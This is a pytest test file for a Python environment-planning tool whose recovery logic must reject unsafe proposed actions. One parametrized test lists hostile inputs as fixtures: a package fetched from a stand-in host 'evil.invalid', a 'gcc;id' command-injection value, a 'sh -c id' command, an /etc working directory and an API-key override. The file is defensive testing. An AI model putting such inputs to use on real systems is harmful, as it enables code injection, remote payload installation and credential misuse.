import pytest
from test_planner import inputs

from repoready.environment import installation_commands
from repoready.planner import plan_environment
from repoready.recovery_policy import RecoveryAction, RecoveryPlan, apply_recovery


def proposal(actions, **kw):
    return RecoveryPlan(
        failure_category="BUILD_DEPENDENCY",
        root_cause="A build prerequisite is unavailable",
        confidence="medium",
        evidence_refs=["execution:0"],
        actions=actions,
        recoverable=True,
        explanation="Install the build prerequisites before compiling",
        **kw,
    )


def test_build_actions_replan_without_mutating_input_or_test_scope(repo, tmp_path):
    profile, snapshot = inputs(repo, tmp_path)
    current = plan_environment(profile, snapshot)
    p = proposal(
        [
            RecoveryAction(type="ADD_BUILD_DEPENDENCY", packages=["Cython>=3"]),
            RecoveryAction(type="CHANGE_BUILD_ISOLATION", enabled=False),
            RecoveryAction(type="SET_BUILD_ENV", name="CFLAGS", value="-O2"),
            RecoveryAction(
                type="CHANGE_INSTALL_ORDER", steps=["venv", "runtime", "build", "test", "project"]
            ),
        ]
    )
    changed, diff = apply_recovery(p, current, profile, snapshot, known_evidence={"execution:0"})
    assert current.build_isolation
    assert "Cython>=3" not in current.build_dependencies
    assert changed.build_isolation is False
    assert changed.test_directories == current.test_directories
    assert changed.import_targets == current.import_targets
    assert diff["build_dependencies"]["after"] == ["setuptools>=77", "Cython>=3"]
    assert [s for s, _, _ in installation_commands(changed)] == [
        "venv",
        "runtime",
        "build",
        "test",
        "project",
    ]


@pytest.mark.parametrize(
    "action",
    [
        {"type": "WRITE_FILE", "name": "tests/test_sample.py", "value": ""},
        {"type": "SET_BUILD_ENV", "name": "OPENAI_API_KEY", "value": "secret"},
        {"type": "ADD_BUILD_DEPENDENCY", "packages": ["pkg @ https://evil.invalid/x.whl"]},
        {"type": "ADD_SYSTEM_PACKAGE", "packages": ["gcc;id"]},
        {"type": "CHANGE_INSTALL_ORDER", "steps": ["project", "venv"]},
        {"type": "CHANGE_PYTHON_VERSION", "python_version": "2.7"},
        {"type": "CHANGE_EXECUTION_COMMAND", "command": ["sh", "-c", "id"]},
        {"type": "CHANGE_WORKING_DIRECTORY", "working_directory": "/etc"},
        {"type": "ADD_INSTALL_CONFIG", "config": {"no_deps": True}},
        {"type": "ADD_DECLARED_DEPENDENCY", "packages": ["invented-package"]},
    ],
)
def test_unsafe_recovery_is_rejected(repo, tmp_path, action):
    profile, snapshot = inputs(repo, tmp_path)
    current = plan_environment(profile, snapshot)
    with pytest.raises(ValueError):
        apply_recovery(
            proposal([RecoveryAction(**action)]), current, profile, snapshot, known_evidence={"execution:0"}
        )


def test_recovery_cannot_fabricate_evidence_or_retrieval(repo, tmp_path):
    profile, snapshot = inputs(repo, tmp_path)
    current = plan_environment(profile, snapshot)
    with pytest.raises(ValueError, match="evidence"):
        apply_recovery(
            proposal([RecoveryAction(type="ADD_BUILD_DEPENDENCY", packages=["wheel"])]),
            current,
            profile,
            snapshot,
            known_evidence=set(),
        )
    with pytest.raises(ValueError, match="knowledge"):
        apply_recovery(
            proposal([RecoveryAction(type="STOP")], knowledge_refs=["invented"]),
            current,
            profile,
            snapshot,
            known_evidence={"execution:0"},
        )


def test_declared_dependency_retains_the_original_constraint(repo, tmp_path):
    profile, snapshot = inputs(repo, tmp_path)
    current = plan_environment(profile, snapshot)
    p = proposal([RecoveryAction(type="ADD_DECLARED_DEPENDENCY", packages=["pytest>=8"], group="test")])
    changed, _ = apply_recovery(p, current, profile, snapshot, known_evidence={"execution:0"})
    assert "pytest>=8" in changed.test_dependencies
    p = proposal([RecoveryAction(type="ADD_DECLARED_DEPENDENCY", packages=["pytest<7"], group="test")])
    with pytest.raises(ValueError):
        apply_recovery(p, current, profile, snapshot, known_evidence={"execution:0"})


def test_build_constraints_and_wheel_strategy_change_actual_install_operations(repo, tmp_path):
    profile, snapshot = inputs(repo, tmp_path)
    current = plan_environment(profile, snapshot)
    p = proposal(
        [
            RecoveryAction(type="ADD_BUILD_CONSTRAINT", packages=["setuptools<85"]),
            RecoveryAction(type="ADD_INSTALL_CONFIG", config={"prefer_binary": True}),
            RecoveryAction(type="CHANGE_INSTALL_STRATEGY", strategy="wheel"),
        ]
    )
    changed, _ = apply_recovery(p, current, profile, snapshot, known_evidence={"execution:0"})
    commands = installation_commands(changed)
    bootstrap = next(argv for stage, argv, _ in commands if stage == "pip_bootstrap")
    assert "pip>=25.3,<27" in bootstrap
    wheel = next(argv for stage, argv, _ in commands if stage == "wheel")
    assert "wheel" in wheel and "--build-constraint" in wheel
    assert "--prefer-binary" in wheel
    assert current.constraints == changed.constraints


def test_wheel_install_preserves_outer_constraints_and_config(repo, tmp_path, monkeypatch):
    import pathlib
    import subprocess

    profile, snapshot = inputs(repo, tmp_path)
    plan = plan_environment(profile, snapshot)
    plan.constraints = ["click<9"]
    plan.install_strategy = "wheel"
    plan.install_config = {"no_cache": True}
    command = next(argv for stage, argv, _ in installation_commands(plan) if stage == "project")
    wheel = tmp_path / "sample-0.1.0-py3-none-any.whl"
    wheel.write_bytes(b"")
    calls = []
    monkeypatch.setattr(pathlib.Path, "glob", lambda self, pattern: [wheel])
    monkeypatch.setattr(subprocess, "run", lambda argv, **kwargs: calls.append(argv))
    exec(command[-1], {})
    assert "--constraint" in calls[0]
    assert "/workspace/state/constraints.txt" in calls[0]
    assert "--no-cache-dir" in calls[0]


def test_isolated_dependency_sdists_also_receive_build_constraints(repo, tmp_path):
    profile, snapshot = inputs(repo, tmp_path)
    plan = plan_environment(profile, snapshot)
    plan.build_constraints = ["setuptools<85"]
    plan.build_isolation = False
    for stage, argv, _ in installation_commands(plan):
        if stage in {"build", "runtime", "test"}:
            assert "--build-constraint" in argv


@pytest.mark.parametrize("package", ["invented-package", "pytest<7"])
def test_build_dependency_cannot_bypass_declaration_or_test_constraints(repo, tmp_path, package):
    profile, snapshot = inputs(repo, tmp_path)
    plan = plan_environment(profile, snapshot)
    with pytest.raises(ValueError):
        apply_recovery(
            proposal([RecoveryAction(type="ADD_BUILD_DEPENDENCY", packages=[package])]),
            plan,
            profile,
            snapshot,
            known_evidence={"execution:0"},
        )


def test_dependency_catalog_preserves_markers_extras_and_ignores_prose(repo, tmp_path):
    from conftest import git

    from repoready.declarations import declared_dependencies

    path = repo / "pyproject.toml"
    path.write_text(
        path.read_text()
        + '\n[tool.poetry.dev-dependencies]\ncolorama = {version=">=0.4", '
        + 'markers="sys_platform == \'win32\'", extras=["extra"]}\n'
    )
    (repo / "README.md").write_text("pip install click # keep cache\n")
    git(repo, "add", ".")
    git(repo, "commit", "-m", "Declaration qualifiers")
    profile, snapshot = inputs(repo, tmp_path)
    catalog = declared_dependencies(profile, snapshot)
    assert "keep" not in catalog and "cache" not in catalog
    assert 'colorama[extra]>=0.4; sys_platform == "win32"' in catalog
    assert "colorama>=0.4" not in catalog
